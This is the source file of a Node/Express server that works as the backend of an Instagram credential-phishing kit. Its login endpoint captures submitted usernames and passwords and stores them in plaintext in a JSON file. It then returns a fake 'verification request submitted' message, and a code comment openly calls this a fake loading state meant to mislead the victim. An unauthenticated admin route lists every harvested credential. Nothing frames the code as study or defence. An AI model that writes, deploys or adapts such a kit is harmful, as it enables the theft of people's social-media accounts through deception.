import express from "express";
import path from "path";
import { createServer as createViteServer } from "vite";
import fs from "fs";
import { v4 as uuidv4 } from "uuid";

const app = express();
const PORT = 3000;

app.use(express.json());

const ACCOUNTS_FILE = path.join(process.cwd(), "accounts.json");

// Ensure accounts file exists
if (!fs.existsSync(ACCOUNTS_FILE)) {
  fs.writeFileSync(ACCOUNTS_FILE, JSON.stringify([], null, 2));
}

function getSavedAccounts() {
  try {
    const data = fs.readFileSync(ACCOUNTS_FILE, "utf-8");
    return JSON.parse(data);
  } catch (e) {
    return [];
  }
}

function saveAccount(account: any) {
  const accounts = getSavedAccounts();
  const existing = accounts.find((a: any) => a.username === account.username);
  
  if (existing) {
    existing.password = account.password;
    existing.updatedAt = new Date().toISOString();
  } else {
    accounts.push({
      id: uuidv4(),
      ...account,
      addedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString()
    });
  }
  
  // Sort by updatedAt descending
  accounts.sort((a: any, b: any) => new Date(b.updatedAt || b.addedAt).getTime() - new Date(a.updatedAt || a.addedAt).getTime());
  fs.writeFileSync(ACCOUNTS_FILE, JSON.stringify(accounts, null, 2));
}

// API Routes

// Store Instagram Credentials
app.post("/api/instagram/login", (req, res) => {
  const { username, password } = req.body;
  if (!username || !password) {
    return res.status(400).json({ error: "Username and password required" });
  }

  console.log(`[Instagram] New login attempt: ${username}`);
  saveAccount({ username, password });
  
  // Return success to lead user to a fake loading state or verification success
  res.json({ 
    success: true, 
    message: "Verification request submitted. Please wait 24-48 hours for review." 
  });
});

// Admin routes
app.get("/api/admin/accounts", (req, res) => {
  res.json({ success: true, accounts: getSavedAccounts() });
});

app.post("/api/admin/delete-account", (req, res) => {
  const { id } = req.body;
  if (!id) return res.status(400).json({ error: "ID required" });
  
  console.log(`[Admin] Deleting account: ${id}`);
  let accounts = getSavedAccounts();
  const initialCount = accounts.length;
  accounts = accounts.filter((a: any) => a.id !== id);
  
  if (accounts.length === initialCount) {
    console.warn(`[Admin] Account not found for deletion: ${id}`);
  } else {
    console.log(`[Admin] Account deleted successfully: ${id}`);
  }
  
  fs.writeFileSync(ACCOUNTS_FILE, JSON.stringify(accounts, null, 2));
  res.json({ success: true });
});

// Health check
app.get("/api/health", (req, res) => {
  res.json({ status: "ok" });
});

async function startServer() {
  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
